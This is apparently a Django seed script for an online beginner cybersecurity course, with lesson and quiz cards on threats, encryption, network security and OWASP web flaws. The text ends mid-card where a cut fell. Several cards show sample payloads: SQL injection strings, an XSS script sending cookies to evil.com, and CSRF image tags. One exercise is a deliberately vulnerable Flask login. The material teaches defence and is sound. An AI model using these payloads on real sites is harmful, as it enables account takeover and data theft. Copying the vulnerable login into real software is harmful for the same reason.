from django.core.management.base import BaseCommand
from django.contrib.auth import get_user_model
from django.utils import timezone
from api.courses.models import CourseCategory, Course, Card

User = get_user_model()

COURSE = {
    "title": "Cybersecurity Fundamentals: Protect Your Digital World",
    "slug": "cybersecurity-fundamentals",
    "subtitle": "From Threat Modeling to Incident Response — Think Like a Defender",
    "description": "Cybersecurity isn't just for specialists. Every developer, manager, and tech professional needs to understand how attacks happen and how to prevent them. This course builds your security mindset from the ground up — covering threats, encryption, network security, web vulnerabilities, and incident response with real-world scenarios.",
    "category_slug": "web-development",
    "difficulty": "beginner",
    "pricing_type": "one_time",
    "price": "69.00",
    "duration_hours": 12,
    "age_group": "18+",
    "language": "en",
    "learning_outcomes": [
        "Understand the CIA triad and apply it to security decisions",
        "Identify and defend against common attack vectors",
        "Implement encryption and authentication properly",
        "Secure networks with firewalls, VPNs, and monitoring",
        "Prevent OWASP Top 10 web vulnerabilities",
        "Plan and execute incident response procedures",
    ],
    "status": "published",
    "is_featured": True,
}

CARDS = [
    {
        "card_id": "k1",
        "card_type": "knowledge",
        "title": "The CIA Triad — Foundation of Security",
        "content": "Every security decision balances three pillars: Confidentiality, Integrity, and Availability. Understanding these principles explains why certain security controls exist and how to evaluate trade-offs.",
        "details": {
            "explanation": "**Confidentiality**: Only authorized users can access information. Broken by data breaches, eavesdropping, stolen credentials.\n\n**Integrity**: Data hasn't been tampered with. Broken by SQL injection, man-in-the-middle attacks, unauthorized edits.\n\n**Availability**: Systems are accessible when needed. Broken by DDoS attacks, ransomware, server failures.\n\nReal-world example: HTTPS provides confidentiality (encryption), integrity (hashing), but can't guarantee availability (a DDoS attack can still take your site down).\n\nSecurity controls often trade off these three. A system that requires biometric authentication plus a hardware key is highly confidential but less available (what if you lose the key?). A system with no authentication is highly available but has zero confidentiality.",
            "example": "When GitHub had a major DDoS attack in 2018 (1.35 Tbps), they didn't lose confidentiality or integrity — no data was stolen or modified. But availability was impacted for millions of developers worldwide for hours. The CIA triad helps you understand that this was an Availability attack, not a data breach.",
            "whyItMatters": "Every security conversation uses this framework. When your manager asks 'how secure is our API?', you need to ask: 'secure against what threat to which pillar?' Without the CIA triad, security discussions become vague and unproductive.",
        },
        "points": 10,
        "order": 1,
        "is_preview": True,
    },
    {
        "card_id": "k2",
        "card_type": "knowledge",
        "title": "Threat Actors — Who Wants to Attack You?",
        "content": "Not all attackers are equal. Understanding who might target you (and why) shapes your defense strategy. The threat landscape ranges from bored teenagers to nation-states.",
        "details": {
            "explanation": "**Script Kiddies**: Low-skill attackers using existing tools. Motivation: ego, curiosity. Threat level: low (but high volume).\n\n**Cybercriminals**: Motivated by money. Use ransomware, phishing, credential theft. Organized, professional. Threat level: high for businesses.\n\n**Hacktivists**: Motivated by ideology (Anonymous, political groups). Target organizations they disagree with. Threat level: medium (mostly DDoS and defacement).\n\n**Insider Threats**: Employees or contractors with legitimate access who abuse it. Hardest to defend against. 34% of data breaches involve insiders (Verizon DBIR).\n\n**Advanced Persistent Threats (APTs)**: Nation-state actors with massive resources, patience, and skill. Target governments, defense contractors, critical infrastructure. Threat level: extreme but rare.\n\n**Your threat model matters**: A small e-commerce site faces cybercriminals and script kiddies. A defense contractor faces APTs. Your security budget and controls should match your threat profile.",
            "example": "In 2014, Sony Pictures was breached by the Guardians of Peace (suspected North Korean APT) in retaliation for a movie. The attackers spent months inside Sony's network, exfiltrating 100TB of data including unreleased films, employee records, and executive emails. This wasn't ransomware — it was a nation-state sending a message. Sony's security was built for cybercriminals, not APTs.",
            "whyItMatters": "If you're securing a blog, you don't need nation-state defenses. If you're securing a hospital, you need to defend against ransomware specifically. Know your enemy to allocate resources correctly.",
        },
        "points": 10,
        "order": 2,
    },
    {
        "card_id": "k3",
        "card_type": "knowledge",
        "title": "Social Engineering — The Human Vulnerability",
        "content": "The weakest link in security isn't technology — it's people. Social engineering exploits human psychology to bypass technical controls. Phishing, pretexting, and tailgating work because humans want to be helpful and avoid confrontation.",
        "details": {
            "explanation": "**Phishing**: Fake emails that appear legitimate, tricking users into clicking malicious links or entering credentials. Spear phishing targets specific individuals with personalized content.\n\n**Pretexting**: Creating a fabricated scenario to extract information. 'Hi, I'm from IT, I need your password to fix your account.' Exploits authority and urgency.\n\n**Baiting**: Leaving infected USB drives in parking lots labeled 'Employee Salaries 2024'. Curiosity kills security.\n\n**Tailgating**: Following authorized personnel through secure doors without badging in. Works because people are polite and don't want to seem rude by challenging someone.\n\n**Quid Pro Quo**: Offering a service in exchange for information. 'I'm calling about your tech support ticket — I need your login to resolve it.'\n\nDefense: Security awareness training, skepticism culture, verification procedures ('I'll call you back at the official IT number'), multi-factor authentication (so stolen passwords aren't enough).",
            "example": "In 2016, the DNC hack started with a spear-phishing email to John Podesta that said 'Someone has your password, click here to change it immediately.' The link went to a fake Google login page. One click, one stolen password, and the entire email archive was exfiltrated. Technical defenses (firewalls, antivirus) were irrelevant — the attack exploited trust.",
            "whyItMatters": "You can have perfect firewalls, encryption, and monitoring — but if an attacker can call your help desk and social engineer a password reset, all technical controls are bypassed. 91% of cyberattacks start with phishing (Proofpoint).",
        },
        "points": 10,
        "order": 3,
    },
    {
        "card_id": "q1",
        "card_type": "quiz",
        "title": "CIA Triad Scenario",
        "content": "A ransomware attack encrypts all files on a company's server, demanding Bitcoin payment for the decryption key. Which part of the CIA triad is primarily violated?",
        "details": {
            "options": [
                "Confidentiality — the attacker can read the files",
                "Integrity — the files have been modified",
                "Availability — the company can't access their files",
                "All three equally",
            ],
            "correctAnswer": 2,
            "explanation": "Availability is the primary violation. Ransomware doesn't steal data (confidentiality) or change the content (integrity) — it locks you out of your own systems. The files still exist and haven't been tampered with, but you can't use them. This is why backups (which restore availability) are the #1 defense against ransomware, not firewalls or encryption.",
        },
        "points": 15,
        "order": 4,
    },
    {
        "card_id": "k4",
        "card_type": "knowledge",
        "title": "Passwords & Authentication — Beyond 'Password123'",
        "content": "Passwords are the most common authentication method and the most commonly broken. Understanding how they're stored and attacked is essential to defending them.",
        "details": {
            "explanation": "**Never store passwords in plaintext**. If your database is breached, every user account is compromised immediately.\n\n**Hashing**: One-way function that turns 'password123' into 'a1b2c3d4...'. Same input always produces same hash. Can't reverse the hash to get the original password.\n\n**But hashing alone isn't enough**: Attackers use rainbow tables (precomputed hashes of common passwords). 'password' hashes to the same value for everyone.\n\n**Salting**: Add random data to each password before hashing. 'password' + 'x7f2q' becomes a unique hash. Rainbow tables become useless because each password is unique even if the underlying text is the same.\n\n**Modern standard**: bcrypt or Argon2 (slow hashing algorithms). They're intentionally slow (100ms per hash) so brute-force attacks take centuries instead of hours.\n\n**Multi-Factor Authentication (MFA)**: Something you know (password) + something you have (phone, hardware key) + something you are (fingerprint). Even if password is stolen, attacker can't access account without the second factor.",
            "example": "In 2012, LinkedIn was breached and 6.5 million password hashes were stolen. The passwords were hashed with SHA-1 but NOT salted. Attackers quickly cracked 90% of them using rainbow tables. Users who reused those passwords on other sites (most people) were compromised everywhere. Proper salting would have made this attack impractical.",
            "whyItMatters": "As a developer, you WILL implement authentication. Using bcrypt with salts and enforcing MFA is the difference between a minor breach and a catastrophic one. 81% of data breaches involve weak or stolen passwords (Verizon DBIR).",
        },
        "points": 10,
        "order": 5,
    },
    {
        "card_id": "k5",
        "card_type": "knowledge",
        "title": "Encryption Fundamentals — Symmetric vs Asymmetric",
        "content": "Encryption scrambles data so only authorized parties can read it. Two fundamentally different approaches exist: symmetric (one key) and asymmetric (two keys). Knowing when to use each is critical.",
        "details": {
            "explanation": "**Symmetric Encryption**: Same key encrypts and decrypts. Fast, efficient. Problem: how do you share the key securely? If you can securely share the key, you could have just shared the data. Examples: AES, ChaCha20.\n\n**Asymmetric Encryption**: Public key encrypts, private key decrypts. Anyone can encrypt a message to you using your public key, but only you (with the private key) can decrypt it. Solves the key distribution problem. Slower than symmetric. Examples: RSA, ECC.\n\n**Real-world uses symmetric + asymmetric together**:\n1. Use asymmetric encryption to securely share a symmetric key\n2. Use that symmetric key to encrypt the actual data\nThis is how TLS (HTTPS) works.\n\n**Signing (authentication)**: Private key signs, public key verifies. Proves the message came from you and wasn't tampered with. Different from encryption (which provides confidentiality).",
            "example": "When you visit https://github.com:\n1. Your browser and GitHub's server exchange public keys (asymmetric)\n2. They agree on a shared symmetric key using those public keys (RSA/ECDH)\n3. All data is encrypted with that symmetric key (AES-256)\n\nWhy both? Asymmetric solves the 'how do we agree on a key?' problem. Symmetric actually encrypts the traffic (because it's 1000x faster).",
            "whyItMatters": "If you use symmetric encryption and hardcode the key in your app, anyone can decompile your app and decrypt all user data. If you use asymmetric encryption for large files, your app will be unusably slow. You need to know which tool fits which job.",
        },
        "points": 10,
        "order": 6,
    },
    {
        "card_id": "a1",
        "card_type": "action",
        "title": "Analyze a Phishing Email",
        "content": "You receive an email: 'Your Amazon account has been locked due to suspicious activity. Click here to verify your identity within 24 hours or your account will be permanently deleted.' The sender is 'security@amazon-support.net'. The link goes to 'amazon-verify.secure-login.com'. List 5 specific red flags that indicate this is phishing.",
        "details": {
            "timeLimit": "15 minutes",
            "expectedOutput": "A numbered list of 5 red flags with explanations:\n1. [Red flag]\n2. [Red flag]\n3. ...\n\nThen: What would you do instead of clicking the link?",
            "instructorTip": "Look for: urgency/fear tactics, sender domain mismatch, suspicious URL, threatening consequences, asking you to 'verify' or 'update' credentials. The correct action: go directly to amazon.com (not via the link), check your account there, or call Amazon directly.",
        },
        "points": 20,
        "order": 7,
    },
    {
        "card_id": "k6",
        "card_type": "knowledge",
        "title": "TLS/SSL — How HTTPS Protects Data in Transit",
        "content": "That little lock icon in your browser represents one of the most important security protocols on the internet. TLS (Transport Layer Security) ensures that data traveling between your browser and a server can't be read or modified by attackers.",
        "details": {
            "explanation": "**Without TLS (plain HTTP)**: Data is sent in cleartext. Anyone on the same WiFi network can read your passwords, credit cards, messages. Trivially easy with tools like Wireshark.\n\n**TLS provides**:\n1. **Encryption**: Data is scrambled using symmetric encryption (AES). Only the browser and server have the key.\n2. **Authentication**: Certificate proves the server is actually who they claim to be (you're talking to the real github.com, not an imposter).\n3. **Integrity**: Data can't be modified in transit without detection (using HMAC).\n\n**How it works**:\n1. Client connects to server, requests TLS\n2. Server sends its certificate (includes public key, signed by a Certificate Authority)\n3. Client verifies certificate is valid and trusted\n4. Client and server perform key exchange to agree on a shared symmetric key (using asymmetric crypto)\n5. All subsequent data is encrypted with that symmetric key\n\n**Certificate Authorities (CAs)**: Trusted third parties (Let's Encrypt, DigiCert) that vouch for server identities. Your browser trusts ~100 root CAs. If a certificate is signed by a trusted CA, your browser accepts it.",
            "example": "In 2011, the DigiNotar CA was hacked. Attackers issued fake certificates for google.com, allowing them to impersonate Google and intercept Gmail traffic in Iran. This demonstrated the weakness: if a single CA is compromised, the entire trust system breaks. Modern browsers now use Certificate Transparency logs and certificate pinning to detect fake certificates.",
            "whyItMatters": "Every form submission, API call, and login MUST use HTTPS. In 2024, browsers mark HTTP sites as 'Not Secure' and Chrome will soon block them entirely. As a developer, always enforce HTTPS in production. As a user, never enter sensitive data on an HTTP page.",
        },
        "points": 10,
        "order": 8,
    },
    {
        "card_id": "k7",
        "card_type": "knowledge",
        "title": "Network Security Basics — Firewalls, IDS, and DMZ",
        "content": "Network security is about controlling who can communicate with whom. Firewalls, intrusion detection systems, and network segmentation form the first line of defense against external attacks.",
        "details": {
            "explanation": "**Firewall**: Controls traffic based on rules. 'Allow port 443 (HTTPS) from anywhere, block everything else.' Can be stateless (packet filtering) or stateful (tracks connections). Most important security device.\n\n**Types**:\n- Network firewall: sits at network perimeter\n- Host firewall: runs on each server (iptables, Windows Firewall)\n- Web Application Firewall (WAF): filters HTTP traffic, blocks SQL injection, XSS\n\n**Intrusion Detection System (IDS)**: Monitors network traffic for suspicious patterns. Alerts on detected threats but doesn't block. Signature-based (known attack patterns) or anomaly-based (statistical deviation).\n\n**Intrusion Prevention System (IPS)**: Like IDS but actively blocks threats. More aggressive, risk of false positives.\n\n**DMZ (Demilitarized Zone)**: Network segment between external network (internet) and internal network. Public-facing servers (web, email) go in DMZ. If DMZ is compromised, internal network is still protected by another firewall.\n\n**Defense in depth**: Multiple layers of security. Attacker must breach firewall, then DMZ, then internal firewall, then server hardening, then application security. Each layer increases cost of attack.",
            "example": "A typical architecture:\n- External firewall: allows only ports 80/443 to DMZ\n- DMZ: contains web servers, load balancer\n- Internal firewall: allows only database port (3306) from specific web server IPs to internal network\n- Internal network: database servers, not accessible from internet\n\nIf the web server is compromised, the attacker can't directly reach the database from the internet — they're blocked by the internal firewall.",
            "whyItMatters": "Flat networks (everything can talk to everything) are indefensible. One compromised laptop means the attacker can pivot to your crown jewels. Segmentation and firewalls force attackers to breach multiple layers, giving you time to detect and respond.",
        },
        "points": 10,
        "order": 9,
    },
    {
        "card_id": "q2",
        "card_type": "quiz",
        "title": "Encryption Type Selection",
        "content": "You're building a chat app where users send encrypted messages to each other. Which encryption approach makes the most sense?",
        "details": {
            "options": [
                "Symmetric encryption with a single hardcoded key for all users",
                "Asymmetric encryption where each user has a public/private key pair",
                "No encryption, rely on HTTPS to protect messages in transit",
                "Hash all messages with bcrypt before sending",
            ],
            "correctAnswer": 1,
            "explanation": "Asymmetric encryption (public/private key pairs) is correct. Each user's messages are encrypted with the recipient's public key, decryptable only by the recipient's private key. Option A fails because everyone shares the same key (no confidentiality between users). Option C only protects data in transit, not at rest on the server (and the server can read everything). Option D doesn't make sense — hashing is one-way, you couldn't decrypt the messages. This is called 'end-to-end encryption' and is how Signal, WhatsApp, and iMessage work.",
        },
        "points": 15,
        "order": 10,
    },
    {
        "card_id": "k8",
        "card_type": "knowledge",
        "title": "Common Network Attacks — MITM, DDoS, DNS Spoofing",
        "content": "Understanding how networks can be attacked helps you defend them. These attacks exploit weaknesses in protocols designed decades ago when security was an afterthought.",
        "details": {
            "explanation": "**Man-in-the-Middle (MITM)**: Attacker positions themselves between client and server, intercepting and potentially modifying traffic. Works on unencrypted WiFi, compromised routers, or via ARP spoofing on LANs. Defense: TLS/HTTPS, VPNs, certificate pinning.\n\n**Distributed Denial of Service (DDoS)**: Overwhelm a server with traffic from thousands of compromised machines (botnet). Server can't distinguish legitimate users from attack traffic. Types: volumetric (flood bandwidth), protocol (exhaust server resources), application-layer (exploit expensive operations). Defense: rate limiting, CDN (Cloudflare), over-provision capacity, traffic scrubbing.\n\n**DNS Spoofing/Cache Poisoning**: Trick a DNS server into returning a fake IP address. User types 'bankofamerica.com', gets sent to attacker's phishing site. Defense: DNSSEC (cryptographically signed DNS records), HTTPS (even if DNS is spoofed, certificate won't match).\n\n**ARP Spoofing**: On a local network, attacker claims to be the router. All traffic flows through attacker's machine first (MITM). Defense: static ARP tables, port security on switches, network segmentation.\n\n**Session Hijacking**: Steal a user's session cookie/token to impersonate them. Common after XSS attacks or on unencrypted networks. Defense: HttpOnly cookies, Secure flag (HTTPS only), short session timeouts, IP binding.",
            "example": "In 2016, Dyn (a major DNS provider) was DDoSed by the Mirai botnet — 100,000+ compromised IoT devices (cameras, DVRs) flooding Dyn with traffic. This took down Twitter, Netflix, Reddit, GitHub, and hundreds of other sites for hours. The attack peaked at 1.2 Tbps. Defense was difficult because the traffic came from legitimate-looking IoT devices across the globe.",
            "whyItMatters": "Public WiFi is a MITM paradise — never access sensitive accounts without a VPN. If you run a web service, DDoS attacks are a question of 'when', not 'if'. Building without considering these attacks means your service will go down when it matters most.",
        },
        "points": 10,
        "order": 11,
    },
    {
        "card_id": "k9",
        "card_type": "knowledge",
        "title": "Wi-Fi Security — WPA3, Evil Twins, and VPNs",
        "content": "Wi-Fi security is critical because wireless signals can be intercepted by anyone within range. Understanding encryption protocols and common attacks prevents your laptop from becoming an attacker's entry point.",
        "details": {
            "explanation": "**Wi-Fi Encryption Evolution**:\n- WEP (1999): Broken, crackable in minutes. Never use.\n- WPA (2003): Vulnerable to dictionary attacks. Deprecated.\n- WPA2 (2004): Secure if using a strong passphrase. Still widely used.\n- WPA3 (2018): Protects against dictionary attacks, forward secrecy, individualized encryption (even on open networks).\n\n**Evil Twin Attack**: Attacker sets up a fake access point with the same name as a legitimate network ('Starbucks WiFi'). Devices auto-connect. All traffic flows through attacker. Defense: VPN, verify network with staff, disable auto-connect.\n\n**KRACK Attack (2017)**: Exploited WPA2's 4-way handshake to decrypt traffic. Demonstrated that even 'secure' protocols have vulnerabilities. Patched in modern devices.\n\n**Open/Public Wi-Fi**: No encryption. All traffic visible to anyone on the network. Coffee shop WiFi, airports, hotels are high-risk. Defense: VPN (encrypts all traffic before it leaves your device), HTTPS for everything.\n\n**VPN (Virtual Private Network)**: Creates an encrypted tunnel from your device to a VPN server. ISP/network admin/attacker sees encrypted gibberish, not your actual traffic. Essential for public WiFi and bypassing geo-restrictions.",
            "example": "At Black Hat 2010, a security researcher set up a fake 'Free Conference WiFi' network. Within 20 minutes, hundreds of conference attendees (security professionals!) connected. He captured email passwords, session cookies, and even live traffic. Lesson: humans always choose convenience over security. Use a VPN.",
            "whyItMatters": "If you connect to public WiFi without a VPN, assume everything you do is being recorded. Banking, email, Slack messages — all visible. WPA3 is better but not yet universal. Always use a VPN on untrusted networks.",
        },
        "points": 10,
        "order": 12,
    },
    {
        "card_id": "d1",
        "card_type": "discussion",
        "title": "Personal Security Breach Experience",
        "content": "Share a time you, or someone you know, was affected by a security breach, phishing attempt, stolen credentials, or malware. What happened? What was the impact? What could have prevented it?",
        "details": {
            "discussionGoal": "Real experiences make security concepts tangible. Analyzing what went wrong and how it could have been prevented builds threat awareness. Sharing stories normalizes security discussions and reduces the stigma of 'I fell for a scam.'",
            "followUp": "After hearing others' stories, what's the most common mistake? Is it technical failure or human failure? What single security habit would have prevented the most breaches shared?",
        },
        "points": 15,
        "order": 13,
    },
    {
        "card_id": "k10",
        "card_type": "knowledge",
        "title": "OWASP Top 10 — The Web's Most Critical Risks",
        "content": "The Open Web Application Security Project (OWASP) publishes a list of the 10 most critical web application security risks. If you're building web apps, this is your checklist. Most breaches exploit these known vulnerabilities.",
        "details": {
            "explanation": "**OWASP Top 10 (2021)**:\n1. Broken Access Control: Users can access data they shouldn't (other users' profiles, admin panels)\n2. Cryptographic Failures: Sensitive data exposed due to weak or missing encryption\n3. Injection: SQL injection, command injection, LDAP injection — attacker's input is executed as code\n4. Insecure Design: Flaws in architecture (no rate limiting, missing security requirements)\n5. Security Misconfiguration: Default passwords, unnecessary services enabled, verbose error messages\n6. Vulnerable and Outdated Components: Using libraries with known CVEs (Common Vulnerabilities and Exposures)\n7. Identification and Authentication Failures: Weak passwords allowed, no MFA, broken session management\n8. Software and Data Integrity Failures: Unsigned packages, compromised CI/CD pipelines\n9. Security Logging and Monitoring Failures: Breaches go undetected for months because no one is watching\n10. Server-Side Request Forgery (SSRF): Tricking the server into making requests to internal services\n\n**Most exploited in 2023**: Injection (#3), Broken Access Control (#1), Security Misconfiguration (#5).\n\n**Defense**: Each OWASP category has documented prevention techniques. Not following them is negligence.",
            "example": "Equifax breach (2017): 147 million Americans' data stolen. Root cause: unpatched Apache Struts vulnerability (OWASP #6: Vulnerable Components). The patch was available for 2 months but wasn't applied. One unpatched server led to the largest data breach in history. Cost: $700M settlement.",
            "whyItMatters": "Every item on the OWASP Top 10 is there because it's actively exploited in the wild, frequently, at scale. Ignoring it is like building a house with no locks because 'no one has broken in yet.' Security isn't optional.",
        },
        "points": 10,
        "order": 14,
    },
    {
        "card_id": "k11",
        "card_type": "knowledge",
        "title": "SQL Injection — How It Works and Prevention",
        "content": "SQL Injection is one of the oldest and most devastating web vulnerabilities. It lets attackers read, modify, or delete your entire database by injecting malicious SQL code through user inputs. Still ranked #3 on OWASP despite being well-understood for 20 years.",
        "details": {
            "explanation": "**How SQL Injection Works**:\n\nVulnerable code:\n```python\nuser_input = request.GET['username']\nquery = f\"SELECT * FROM users WHERE username = '{user_input}'\"\ndb.execute(query)\n```\n\nAttacker enters: `admin' OR '1'='1`\n\nResulting query:\n```sql\nSELECT * FROM users WHERE username = 'admin' OR '1'='1'\n```\n\n'1'='1' is always true, so this returns ALL users, bypassing authentication.\n\nWorse attack: `'; DROP TABLE users; --`\n\nResulting query:\n```sql\nSELECT * FROM users WHERE username = ''; DROP TABLE users; --'\n```\n\nThis executes two statements: the SELECT (returns nothing) and DROP TABLE (deletes the entire users table). The `--` comments out the rest.\n\n**Prevention**:\n1. **Parameterized queries / Prepared statements** (99% solution):\n```python\nquery = \"SELECT * FROM users WHERE username = ?\"\ndb.execute(query, (user_input,))\n```\nThe database treats user_input as data, never as SQL code.\n\n2. **ORM** (Django ORM, SQLAlchemy): Built-in parameterization\n3. **Input validation**: Whitelist allowed characters\n4. **Least privilege**: Database user shouldn't have DROP TABLE permissions",
            "example": "In 2015, TalkTalk (UK ISP) was breached via SQL injection. 157,000 customers' data stolen including bank details. The vulnerability was basic — no parameterized queries. A teenager was arrested. The company paid £400,000 in fines and lost £60M in reputation damage. The fix would have taken 10 minutes: use parameterized queries.",
            "whyItMatters": "SQL injection is 100% preventable. If your app is vulnerable to it, you either didn't know better (now you do) or were negligent. It's the web security equivalent of leaving your front door unlocked and wondering why you got robbed.",
        },
        "points": 10,
        "order": 15,
    },
    {
        "card_id": "k12",
        "card_type": "knowledge",
        "title": "Cross-Site Scripting (XSS) — Injecting Malicious Scripts",
        "content": "XSS lets attackers inject JavaScript into your web pages, which then runs in other users' browsers. This can steal cookies, hijack sessions, deface pages, or redirect users to phishing sites. OWASP ranks it as a critical threat because it's common and high-impact.",
        "details": {
            "explanation": "**Three Types of XSS**:\n\n**1. Stored XSS (Persistent)**: Malicious script is saved to the database (e.g., in a comment or profile bio) and served to all users who view it.\nExample: Attacker posts: `<script>fetch('https://evil.com?cookie='+document.cookie)</script>` in a forum comment. Everyone who loads that page sends their cookies to evil.com.\n\n**2. Reflected XSS**: Script is in the URL, reflected back by the server without sanitization.\nExample: Search page shows 'Results for: [user input]'\nURL: `example.com/search?q=<script>alert('XSS')</script>`\nPage renders: Results for: <script>alert('XSS')</script>\nScript executes in victim's browser.\n\n**3. DOM-based XSS**: Vulnerability is in client-side JavaScript, not server.\nExample: `document.getElementById('output').innerHTML = location.hash`\nURL: `example.com#<img src=x onerror=alert('XSS')>`\nJavaScript inserts attacker's HTML directly into DOM.\n\n**Impact**: Session hijacking, keylogging, phishing, defacement, cryptomining.\n\n**Prevention**:\n1. **Escape output**: Convert `<` to `&lt;`, `>` to `&gt;` (HTML entities)\n2. **Use templating engines** that auto-escape (Django, React)\n3. **Content Security Policy (CSP)**: HTTP header that blocks inline scripts\n4. **HttpOnly cookies**: JavaScript can't access them (even if XSS succeeds)\n5. **Input validation**: Whitelist allowed characters",
            "example": "In 2018, British Airways was fined £183M after a Magecart attack (XSS-based). Attackers injected a script into BA's payment page that stole 380,000 customers' credit card details in real-time as they typed. The script ran for 15 days undetected. Proper CSP and XSS prevention would have blocked this.",
            "whyItMatters": "If users can submit content (comments, profiles, reviews), your app is vulnerable to XSS unless you explicitly prevent it. Modern frameworks help, but you can still bypass them with innerHTML, dangerouslySetInnerHTML, or eval(). Always escape user input.",
        },
        "points": 10,
        "order": 16,
    },
    {
        "card_id": "q3",
        "card_type": "quiz",
        "title": "SQL Injection Prevention",
        "content": "Which of the following is the MOST effective defense against SQL injection?",
        "details": {
            "options": [
                "Blacklist dangerous keywords like 'DROP', 'DELETE', 'UNION'",
                "Use client-side JavaScript to validate input before submitting",
                "Use parameterized queries (prepared statements)",
                "Limit database user permissions to read-only",
            ],
            "correctAnswer": 2,
            "explanation": "Parameterized queries (C) are the gold standard. They separate SQL code from data, so user input is never interpreted as SQL. Option A (blacklisting) fails because attackers can bypass filters (e.g., 'DR' + 'OP', URL encoding). Option B (client-side validation) is useless — attackers bypass it by sending requests directly via curl. Option D (read-only DB user) helps limit damage but doesn't prevent SQL injection itself — attackers can still read sensitive data. Always use parameterized queries.",
        },
        "points": 15,
        "order": 17,
    },
    {
        "card_id": "a2",
        "card_type": "action",
        "title": "Find Vulnerabilities in Code",
        "content": "Review this Python Flask code snippet. Identify at least 3 security vulnerabilities and explain how to fix each.\n\n```python\n@app.route('/login', methods=['POST'])\ndef login():\n    username = request.form['username']\n    password = request.form['password']\n    query = f\"SELECT * FROM users WHERE username='{username}' AND password='{password}'\"\n    user = db.execute(query).fetchone()\n    if user:\n        session['user_id'] = user['id']\n        return redirect('/dashboard')\n    return 'Invalid credentials'\n```",
        "details": {
            "timeLimit": "20 minutes",
            "expectedOutput": "A numbered list of vulnerabilities with explanations and fixes:\n1. [Vulnerability] — [How to exploit] — [Fix]\n2. ...\n3. ...",
            "instructorTip": "Hints: SQL injection (parameterized queries), plaintext passwords (hashing with bcrypt), no rate limiting (brute-force attack), session fixation (regenerate session ID after login), HTTP instead of HTTPS (session cookie stolen), no CSRF protection.",
        },
        "points": 25,
        "order": 18,
    },
    {
        "card_id": "k13",
        "card_type": "knowledge",
        "title": "CSRF, Clickjacking, and Session Hijacking",
        "content": "These attacks exploit trust — trust between browsers and servers, trust between users and interfaces. Understanding them prevents you from building systems where users can be tricked into performing actions they didn't intend.",
        "details": {
            "explanation": "**Cross-Site Request Forgery (CSRF)**: Attacker tricks victim's browser into making a request to a site where the victim is authenticated.\nExample: Victim is logged into bank.com. Attacker sends email with:\n```html\n<img src=\"https://bank.com/transfer?to=attacker&amount=1000\">\n```\nBrowser automatically includes bank.com cookies with the request (browser behavior). Transfer executes without victim's knowledge.\nDefense: CSRF tokens (secret value in form, validated on server), SameSite cookie attribute, check Referer header.\n\n**Clickjacking (UI Redressing)**: Trick user into clicking something they didn't intend by overlaying invisible iframes.\nExample: Attacker creates a page with 'Click here for free iPhone!' button. Underneath (invisible iframe) is the bank.com 'Transfer $1000' button, perfectly aligned. User clicks, transfer happens.\nDefense: X-Frame-Options: DENY header (prevents page from being iframed), Content-Security-Policy frame-ancestors directive.\n\n**Session Hijacking**: Steal a user's session cookie/token to impersonate them.\nMethods: XSS attack, network sniffing (HTTP), physical access (cookies in browser dev tools).\nDefense: HttpOnly cookies (JavaScript can't access), Secure flag (only sent over HTTPS), short session timeouts, IP address binding, regenerate session ID on login.",
            "example": "In 2008, a CSRF vulnerability in home routers let attackers change DNS settings remotely. Victim visits attacker's website, which contains:\n```html\n<img src=\"http://192.168.1.1/admin/set_dns?dns=attacker_server\">\n```\nMost users never changed their router's default password (admin/admin). Browser sent authenticated request to router, changed DNS. Victim's traffic now goes through attacker's DNS server (phishing, logging).",
            "whyItMatters": "These attacks work even with HTTPS, strong passwords, and firewalls. They exploit the trust model of the web itself. Every form submission must include CSRF protection. Every page must set X-Frame-Options. Every cookie must be HttpOnly and Secure.",
        },
        "points": 10,
        "order": 19,
    },
    {
        "card_id": "q4",
        "card_type": "quiz",
        "title": "Web Vulnerability Identification",
        "content": "A web app displays search results like this: 'You searched for: [user's query]'. The query is taken from the URL and inserted directly into the HTML without escaping. What vulnerability is this?",
        "details": {
            "options": [
                "SQL Injection",
                "Cross-Site Request Forgery (CSRF)",
                "Reflected Cross-Site Scripting (XSS)",
                "Broken Authentication",
            ],
            "correctAnswer": 2,
            "explanation": "Reflected XSS (C). User input from the URL is reflected back into the HTML without escaping. Attacker can craft a URL like: example.com/search?q=<script>alert('XSS')</script> and trick users into clicking it. The script runs in the victim's browser. This isn't SQL Injection (no database query), CSRF (no state-changing action), or Broken Authentication (authentication isn't involved). Always escape user input before displaying it.",
        },
        "points": 15,
        "order": 20,
    },
    {
        "card_id": "k14",
        "card_type": "knowledge",
        "title": "Secure Development Lifecycle (SDL)",
        "content": "Security bolted on at the end fails. The Secure Development Lifecycle integrates security at every stage of development — from requirements gathering to post-deployment monitoring. It's a mindset shift from 'build first, secure later' to 'security by design.'",
        "details": {
            "explanation": "**SDL Phases**:\n\n**1. Requirements**: Define security requirements alongside functional ones. 'User can upload files' → must include: file type validation, size limits, malware scanning, access control.\n\n**2. Design**: Threat modeling (what can go wrong?), architecture review, choose secure frameworks. Example: 'How could an attacker abuse the file upload feature?' Design defenses before writing code.\n\n**3. Implementation**: Use secure coding guidelines, code review focused on security, static analysis tools (linters that detect SQL injection, XSS). Peer review catches mistakes.\n\n**4. Testing**: Security testing (penetration testing, fuzzing, vulnerability scanning), not just functional testing. Run OWASP ZAP or Burp Suite against your app.\n\n**5. Deployment**: Configuration hardening (disable default accounts, unnecessary services), secrets management (no hardcoded passwords), principle of least privilege, monitoring/logging.\n\n**6. Maintenance**: Patch dependencies regularly, monitor for breaches, incident response planning.\n\n**Shift-left security**: Address vulnerabilities as early as possible. Fixing a security bug in design phase costs $100. In production after a breach, it costs $100,000 (Forrester).",
            "example": "Microsoft's SDL (adopted after the Windows XP worm epidemic) reduced security vulnerabilities in Windows by 50% between 2003-2008. Key changes: mandatory threat modeling, security training for all developers, fuzzing before release, immediate response team. Result: Windows 7 was far more secure than XP, despite being more complex.",
            "whyItMatters": "Security isn't a feature you add at the end — it's architectural. A house built on a shaky foundation can't be fixed by adding locks later. SDL prevents vulnerabilities from being introduced in the first place, rather than patching them after breaches.",
        },
        "points": 10,
        "order": 21,
    },
    {
        "card_id": "k15",
        "card_type": "knowledge",
        "title": "Input Validation & Output Encoding",
        "content": "Never trust user input. This principle underlies most security vulnerabilities — SQL injection, XSS, command injection, path traversal. Input validation (what you accept) and output encoding (how you display it) are your first line of defense.",
        "details": {
